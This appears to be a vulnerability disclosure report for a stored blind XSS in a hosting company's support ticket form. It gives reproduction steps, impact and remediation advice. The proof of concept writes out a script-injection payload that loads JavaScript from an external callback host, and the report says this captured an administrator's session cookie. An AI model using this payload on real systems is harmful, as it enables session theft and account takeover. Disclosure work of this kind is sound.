## Title
Blind XSS - ZAP-Hosting

## Description
A Stored Blind Cross-Site Scripting (XSS) vulnerability was identified in the ZAP-Hosting support ticket functionality. The Name, Subject, and Message fields accept user-controlled content that is stored and later displayed in the support administration panel. The injected JavaScript executes when an administrator opens the submitted ticket, generating an external callback.

**Affected URL:** https://contact.pwnedbox.site/  
**Ticket URL:** https://contact.pwnedbox.site/index.php?view=ticket&id=3

## Steps to Reproduce
1. Visit the ZAP-Hosting support page and navigate to the support ticket submission form.
2. Insert the supplied XSS payload into the Name, Subject, and Message fields.
3. Enter a valid email address and complete the CAPTCHA verification.
4. Submit the support ticket.
5. Wait for an administrator to review the ticket and monitor XSS.Report for incoming callbacks.

## POC (Proof of Concept)

**Target URL:** https://contact.pwnedbox.site/

**HTTP Method:** POST

**Affected Fields:** Name, Subject, and Message.

**Payload:**
```html
'"><script src=https://xss.report/c/hakama6969></script>
```

**Request Parameters:**
```text
Name: '"><script src=https://xss.report/c/hakama6969></script>
Subject: '"><script src=https://xss.report/c/hakama6969></script>
Message: '"><script src=https://xss.report/c/hakama6969></script>
Email: test@gmail.com
```

**Observed Result:**

The application successfully created the submitted support request as Ticket #3. When the administrator accessed the ticket through the following URL, the injected JavaScript executed and generated callbacks to the external XSS reporting service:

`https://contact.pwnedbox.site/index.php?view=ticket&id=3`

The supplied callback evidence also indicated:
- **Execution Page:** The administrative ticket-view page.
- **Referrer:** The administrator panel.
- **Cookie Information:** A PHP session cookie value was recorded by XSS.Report.

This confirms script execution in the administrative browsing context and exposure of session-cookie information. Successful session hijacking was not independently demonstrated.

**Screenshot:**

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/4d1ec90a-648b-4873-ba9b-457e01d094d4" />

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/8fcb8b3c-f357-4b12-bd74-4c1cb18f93fd" />

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/09bc7c34-419b-4d1a-81ac-9507df8eaa2c" />

## Impact
An attacker could submit a specially crafted support ticket that executes JavaScript when an administrator reviews the submitted request.

Potential consequences include:
- Execution of attacker-controlled JavaScript in the administrator's browser.
- Exposure of sensitive information accessible through the administrative interface.
- Disclosure of session-cookie information if the cookie is accessible to JavaScript.
- Potential session hijacking if the captured cookie is valid and reusable.
- Unauthorized actions through the administrator's authenticated session, depending on application protections.

## Remediation
1. Apply context-aware output encoding to all ticket fields before displaying submitted content in the administration panel.
2. Treat Name, Subject, and Message values as untrusted input and prevent them from being interpreted as executable HTML or JavaScript.
3. Use safe templating methods instead of directly inserting user-controlled content into HTML or DOM contexts.
4. Configure session cookies with the `HttpOnly`, `Secure`, and appropriate `SameSite` attributes.
5. Implement a restrictive Content Security Policy (CSP) to reduce the risk of injected scripts executing.
6. Review existing support tickets and safely handle any previously stored malicious content.
